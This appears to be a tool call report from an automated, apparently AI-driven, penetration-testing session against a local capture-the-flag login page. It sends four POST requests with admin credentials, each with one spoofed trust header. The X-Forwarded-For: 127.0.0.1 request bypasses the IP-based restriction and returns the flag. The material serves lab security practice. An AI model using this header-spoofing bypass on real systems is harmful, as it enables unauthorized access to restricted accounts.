# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Ms7EWhidEC9a52R5FOZ3d4tcNd
- **Identifier**: header_trust_test

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 4
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 4
method: GET
packet: "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32879\r\nContent-Type: application/x-www-form-urlencoded\r\n{{list::row(X-Forwarded-For: 127.0.0.1|Cookie: admin=1; is_admin=1|Referer: http://127.0.0.1/index.php|X-Real-IP: 127.0.0.1)}}\r\n\r\nusername=admin&password=admin"
query: {}
redirect-times: 3
runtime_id: eac2abc7-6572-4669-ab5f-19dcbdbe48e8
timeout: 10
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 3250,
      "duration_ms": 7,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32879\r\nContent-Type: application/x-www-form-urlencoded\r\nX-Forwarded-For: 127.0.0.1\r\nContent-Length: 29\r\n\r\nusername=admin\u0026password=admin",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 177,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 12:15:12 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3250\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 03\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1, h2, h3 {\n            text-shadow: 2px 2px #000000; /* Black shadow for more readability */\n            color: #FFFFFF; /* White text color */\n        }\n        img {\n            max-width: 80%; /* Ensure image does not exceed the width of the screen */\n            height: auto; /* Maintain aspect ratio */\n        }\n        form {\n            margin-top: 20px; /* Add space above the form */\n            background-color: #FFFFFF; /* White background for the form */\n            padding: 20px; /* Padding inside the form */\n            border-radius: 10px; /* Rounded corners for the form */\n            display: inline-block; /* Center the form on the page */\n            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */\n        }\n        input[type=\"text\"], input[type=\"password\"] {\n            margin: 10px 0; /* Margin for top and bottom */\n            padding: 10px; /* Padding inside the input fields */\n            width: 200px; /* Set width for input fields */\n            border: 1px solid #ddd; /* Subtle border style */\n            border-radius: 5px; /* Rounded corners for the input fields */\n        }\n        button {\n            background-color: #6495ED; /* Cornflower blue background for the button */\n            color: #FFFFFF; /* White text color */\n            padding: 10px 20px; /* Padding inside the button */\n            border: none; /* No border for the button */\n            border-radius: 5px; /* Rounded corners for the button */\n            cursor: pointer; /* Pointer cursor on hover */\n            font-size: 16px; /* Larger text for the button */\n        }\n        button:hover {\n            background-color: #4169E1; /* Slightly darker blue on hover */\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eWelcome to Springfield!\u003c/h1\u003e\n    \u003cform action=\"index.php\" method=\"POST\"\u003e\n        Username: \u003cinput type=\"text\" name=\"username\"\u003e\u003cbr\u003e\n        Password: \u003cinput type=\"password\" name=\"password\"\u003e\u003cbr\u003e\n        \u003cbutton type=\"submit\"\u003eLogin\u003c/button\u003e\n    \u003c/form\u003e\n    \u003ccenter\u003e\u003ch2\u003eWelcome Admin\u003c/h2\u003e\u003c/center\u003e\u003ccenter\u003e\u003ch3\u003eCongratulations, here is the flag: flag{0860966c-999f-4fbb-8072-0187ae47abec}\u003c/h3\u003e\u003c/center\u003e\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3266170919.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 12:15:12 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3250\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 03\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1, h2, h3 {\n            text-shadow: 2px 2px #000000; /* Black shadow for more readability */\n            color: #FFFFFF; /* White text color */\n        }\n        img {\n            max-width: 80%; /* Ensure image does not exceed the width of the screen */\n            height: auto; /* Maintain aspect ratio */\n        }\n        form {\n            margin-top: 20px; /* Add space above the form */\n            background-color: #FFFFFF; /* White background for the form */\n            padding: 20px; /* Padding inside the form */\n            border-radius: 10px; /* Rounded corners for the form */\n            display: inline-block; /* Center the form on the page */\n            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */\n        }\n        input[type=\"text\"], input[type=\"password\"] {\n            margin: 10px 0; /* Margin for top and bottom */\n            padding: 10px; /* Padding inside the input fields */\n            width: 200px; /* Set width for input fields */\n            border: 1px solid #ddd; /* Subtle border style */\n            border-radius: 5px; /* Rounded corners for the input fields */\n        }\n        button {\n            background-color: #6495ED; /* Cornflower blue background for the button */\n            color: #FFFFFF; /* White text color */\n            padding: 10px 20px; /* Padding inside the button */\n            border: none; /* No border for the button */\n            border-radius: 5px; /* Rounded corners for the button */\n            cursor: pointer; /* Pointer cursor on hover */\n            font-size: 16px; /* Larger text for the button */\n        }\n        button:hover {\n            background-color: #4169E1; /* Slightly darker blue on hover */\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eWelcome to Springfield!\u003c/h1\u003e\n    \u003cform action=\"index.php\" method=\"POST\"\u003e\n        Username: \u003cinput type=\"text\" name=\"username\"\u003e\u003cbr\u003e\n        Password: \u003cinput type=\"password\" name=\"password\"\u003e\u003cbr\u003e\n        \u003cbutton type=\"submit\"\u003eLogin\u003c/button\u003e\n    \u003c/form\u003e\n    \u003ccenter\u003e\u003ch2\u003eWelcome Admin\u003c/h2\u003e\u003c/center\u003e\u003ccenter\u003e\u003ch3\u003eCongratulations, here is the flag: flag{0860966c-999f-4fbb-8072-0187ae47abec}\u003c/h3\u003e\u003c/center\u003e\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_received": true,
      "response_size": 3449,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32879/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 3178,
      "duration_ms": 27,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32879\r\nContent-Type: application/x-www-form-urlencoded\r\nCookie: admin=1; is_admin=1\r\nContent-Length: 29\r\n\r\nusername=admin\u0026password=admin",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 178,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 12:15:12 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3178\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 03\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1, h2, h3 {\n            text-shadow: 2px 2px #000000; /* Black shadow for more readability */\n            color: #FFFFFF; /* White text color */\n        }\n        img {\n            max-width: 80%; /* Ensure image does not exceed the width of the screen */\n            height: auto; /* Maintain aspect ratio */\n        }\n        form {\n            margin-top: 20px; /* Add space above the form */\n            background-color: #FFFFFF; /* White background for the form */\n            padding: 20px; /* Padding inside the form */\n            border-radius: 10px; /* Rounded corners for the form */\n            display: inline-block; /* Center the form on the page */\n            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */\n        }\n        input[type=\"text\"], input[type=\"password\"] {\n            margin: 10px 0; /* Margin for top and bottom */\n            padding: 10px; /* Padding inside the input fields */\n            width: 200px; /* Set width for input fields */\n            border: 1px solid #ddd; /* Subtle border style */\n            border-radius: 5px; /* Rounded corners for the input fields */\n        }\n        button {\n            background-color: #6495ED; /* Cornflower blue background for the button */\n            color: #FFFFFF; /* White text color */\n            padding: 10px 20px; /* Padding inside the button */\n            border: none; /* No border for the button */\n            border-radius: 5px; /* Rounded corners for the button */\n            cursor: pointer; /* Pointer cursor on hover */\n            font-size: 16px; /* Larger text for the button */\n        }\n        button:hover {\n            background-color: #4169E1; /* Slightly darker blue on hover */\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eWelcome to Springfield!\u003c/h1\u003e\n    \u003cform action=\"index.php\" method=\"POST\"\u003e\n        Username: \u003cinput type=\"text\" name=\"username\"\u003e\u003cbr\u003e\n        Password: \u003cinput type=\"password\" name=\"password\"\u003e\u003cbr\u003e\n        \u003cbutton type=\"submit\"\u003eLogin\u003c/button\u003e\n    \u003c/form\u003e\n    \u003ccenter\u003e\u003ch3\u003eAccess Restricted to Internal Employees only\u003c/h3\u003e\u003c/center\u003e\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3350574531.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 12:15:12 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3178\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 03\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1, h2, h3 {\n            text-shadow: 2px 2px #000000; /* Black shadow for more readability */\n            color: #FFFFFF; /* White text color */\n        }\n        img {\n            max-width: 80%; /* Ensure image does not exceed the width of the screen */\n            height: auto; /* Maintain aspect ratio */\n        }\n        form {\n            margin-top: 20px; /* Add space above the form */\n            background-color: #FFFFFF; /* White background for the form */\n            padding: 20px; /* Padding inside the form */\n            border-radius: 10px; /* Rounded corners for the form */\n            display: inline-block; /* Center the form on the page */\n            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */\n        }\n        input[type=\"text\"], input[type=\"password\"] {\n            margin: 10px 0; /* Margin for top and bottom */\n            padding: 10px; /* Padding inside the input fields */\n            width: 200px; /* Set width for input fields */\n            border: 1px solid #ddd; /* Subtle border style */\n            border-radius: 5px; /* Rounded corners for the input fields */\n        }\n        button {\n            background-color: #6495ED; /* Cornflower blue background for the button */\n            color: #FFFFFF; /* White text color */\n            padding: 10px 20px; /* Padding inside the button */\n            border: none; /* No border for the button */\n            border-radius: 5px; /* Rounded corners for the button */\n            cursor: pointer; /* Pointer cursor on hover */\n            font-size: 16px; /* Larger text for the button */\n        }\n        button:hover {\n            background-color: #4169E1; /* Slightly darker blue on hover */\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eWelcome to Springfield!\u003c/h1\u003e\n    \u003cform action=\"index.php\" method=\"POST\"\u003e\n        Username: \u003cinput type=\"text\" name=\"username\"\u003e\u003cbr\u003e\n        Password: \u003cinput type=\"password\" name=\"password\"\u003e\u003cbr\u003e\n        \u003cbutton type=\"submit\"\u003eLogin\u003c/button\u003e\n    \u003c/form\u003e\n    \u003ccenter\u003e\u003ch3\u003eAccess Restricted to Internal Employees only\u003c/h3\u003e\u003c/center\u003e\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_received": true,
      "response_size": 3377,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32879/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 3178,
      "duration_ms": 18,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32879\r\nContent-Type: application/x-www-form-urlencoded\r\nReferer: http://127.0.0.1/index.php\r\nContent-Length: 29\r\n\r\nusername=admin\u0026password=admin",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 186,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 12:15:12 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3178\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 03\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1, h2, h3 {\n            text-shadow: 2px 2px #000000; /* Black shadow for more readability */\n            color: #FFFFFF; /* White text color */\n        }\n        img {\n            max-width: 80%; /* Ensure image does not exceed the width of the screen */\n            height: auto; /* Maintain aspect ratio */\n        }\n        form {\n            margin-top: 20px; /* Add space above the form */\n            background-color: #FFFFFF; /* White background for the form */\n            padding: 20px; /* Padding inside the form */\n            border-radius: 10px; /* Rounded corners for the form */\n            display: inline-block; /* Center the form on the page */\n            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */\n        }\n        input[type=\"text\"], input[type=\"password\"] {\n            margin: 10px 0; /* Margin for top and bottom */\n            padding: 10px; /* Padding inside the input fields */\n            width: 200px; /* Set width for input fields */\n            border: 1px solid #ddd; /* Subtle border style */\n            border-radius: 5px; /* Rounded corners for the input fields */\n        }\n        button {\n            background-color: #6495ED; /* Cornflower blue background for the button */\n            color: #FFFFFF; /* White text color */\n            padding: 10px 20px; /* Padding inside the button */\n            border: none; /* No border for the button */\n            border-radius: 5px; /* Rounded corners for the button */\n            cursor: pointer; /* Pointer cursor on hover */\n            font-size: 16px; /* Larger text for the button */\n        }\n        button:hover {\n            background-color: #4169E1; /* Slightly darker blue on hover */\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eWelcome to Springfield!\u003c/h1\u003e\n    \u003cform action=\"index.php\" method=\"POST\"\u003e\n        Username: \u003cinput type=\"text\" name=\"username\"\u003e\u003cbr\u003e\n        Password: \u003cinput type=\"password\" name=\"password\"\u003e\u003cbr\u003e\n        \u003cbutton type=\"submit\"\u003eLogin\u003c/button\u003e\n    \u003c/form\u003e\n    \u003ccenter\u003e\u003ch3\u003eAccess Restricted to Internal Employees only\u003c/h3\u003e\u003c/center\u003e\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1945995757.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 12:15:12 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3178\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 03\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1,

... [truncated 614 tokens, 52083 bytes and 556 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

003c/button\u003e\n    \u003c/form\u003e\n    \u003ccenter\u003e\u003ch3\u003eAccess Restricted to Internal Employees only\u003c/h3\u003e\u003c/center\u003e\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_received": true,
      "response_size": 3377,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32879/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 3178,
      "duration_ms": 23,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32879\r\nContent-Type: application/x-www-form-urlencoded\r\nX-Real-IP: 127.0.0.1\r\nContent-Length: 29\r\n\r\nusername=admin\u0026password=admin",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 171,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 12:15:12 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3178\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 03\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1, h2, h3 {\n            text-shadow: 2px 2px #000000; /* Black shadow for more readability */\n            color: #FFFFFF; /* White text color */\n        }\n        img {\n            max-width: 80%; /* Ensure image does not exceed the width of the screen */\n            height: auto; /* Maintain aspect ratio */\n        }\n        form {\n            margin-top: 20px; /* Add space above the form */\n            background-color: #FFFFFF; /* White background for the form */\n            padding: 20px; /* Padding inside the form */\n            border-radius: 10px; /* Rounded corners for the form */\n            display: inline-block; /* Center the form on the page */\n            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */\n        }\n        input[type=\"text\"], input[type=\"password\"] {\n            margin: 10px 0; /* Margin for top and bottom */\n            padding: 10px; /* Padding inside the input fields */\n            width: 200px; /* Set width for input fields */\n            border: 1px solid #ddd; /* Subtle border style */\n            border-radius: 5px; /* Rounded corners for the input fields */\n        }\n        button {\n            background-color: #6495ED; /* Cornflower blue background for the button */\n            color: #FFFFFF; /* White text color */\n            padding: 10px 20px; /* Padding inside the button */\n            border: none; /* No border for the button */\n            border-radius: 5px; /* Rounded corners for the button */\n            cursor: pointer; /* Pointer cursor on hover */\n            font-size: 16px; /* Larger text for the button */\n        }\n        button:hover {\n            background-color: #4169E1; /* Slightly darker blue on hover */\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eWelcome to Springfield!\u003c/h1\u003e\n    \u003cform action=\"index.php\" method=\"POST\"\u003e\n        Username: \u003cinput type=\"text\" name=\"username\"\u003e\u003cbr\u003e\n        Password: \u003cinput type=\"password\" name=\"password\"\u003e\u003cbr\u003e\n        \u003cbutton type=\"submit\"\u003eLogin\u003c/button\u003e\n    \u003c/form\u003e\n    \u003ccenter\u003e\u003ch3\u003eAccess Restricted to Internal Employees only\u003c/h3\u003e\u003c/center\u003e\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2989558078.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 12:15:12 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3178\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 03\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1, h2, h3 {\n            text-shadow: 2px 2px #000000; /* Black shadow for more readability */\n            color: #FFFFFF; /* White text color */\n        }\n        img {\n            max-width: 80%; /* Ensure image does not exceed the width of the screen */\n            height: auto; /* Maintain aspect ratio */\n        }\n        form {\n            margin-top: 20px; /* Add space above the form */\n            background-color: #FFFFFF; /* White background for the form */\n            padding: 20px; /* Padding inside the form */\n            border-radius: 10px; /* Rounded corners for the form */\n            display: inline-block; /* Center the form on the page */\n            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */\n        }\n        input[type=\"text\"], input[type=\"password\"] {\n            margin: 10px 0; /* Margin for top and bottom */\n            padding: 10px; /* Padding inside the input fields */\n            width: 200px; /* Set width for input fields */\n            border: 1px solid #ddd; /* Subtle border style */\n            border-radius: 5px; /* Rounded corners for the input fields */\n        }\n        button {\n            background-color: #6495ED; /* Cornflower blue background for the button */\n            color: #FFFFFF; /* White text color */\n            padding: 10px 20px; /* Padding inside the button */\n            border: none; /* No border for the button */\n            border-radius: 5px; /* Rounded corners for the button */\n            cursor: pointer; /* Pointer cursor on hover */\n            font-size: 16px; /* Larger text for the button */\n        }\n        button:hover {\n            background-color: #4169E1; /* Slightly darker blue on hover */\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eWelcome to Springfield!\u003c/h1\u003e\n    \u003cform action=\"index.php\" method=\"POST\"\u003e\n        Username: \u003cinput type=\"text\" name=\"username\"\u003e\u003cbr\u003e\n        Password: \u003cinput type=\"password\" name=\"password\"\u003e\u003cbr\u003e\n        \u003cbutton type=\"submit\"\u003eLogin\u003c/button\u003e\n    \u003c/form\u003e\n    \u003ccenter\u003e\u003ch3\u003eAccess Restricted to Internal Employees only\u003c/h3\u003e\u003c/center\u003e\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_received": true,
      "response_size": 3377,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32879/index.php"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2522248402.txt",
  "request_completed_count": 4,
  "request_count": 4,
  "request_sent_count": 4,
  "response_received_count": 4,
  "status_code_distribution": {
    "200": 4
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 4 requests, concurrent=4 ===
[info] [1/4] http://127.0.0.1:32879/index.php -> status=200, body=3250 bytes, duration=7ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/4] http://127.0.0.1:32879/index.php -> status=200, body=3178 bytes, duration=18ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/4] http://127.0.0.1:32879/index.php -> status=200, body=3178 bytes, duration=23ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/4] http://127.0.0.1:32879/index.php -> status=200, body=3178 bytes, duration=27ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2522248402.txt
[info] === Batch Request Summary ===
Total: 4, Sent: 4, Responses: 4, Filtered: 0, Transport errors: 0
Status distribution: map[200:4]

--- Request #1 ---
URL: http://127.0.0.1:32879/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 3250 bytes
Duration: 7ms
request #1 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32879
Content-Type: application/x-www-form-urlencoded
X-Forwarded-For: 127.0.0.1
Content-Length: 29

username=admin&password=admin
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3266170919.txt
Response:
HTTP/1.1 200 OK
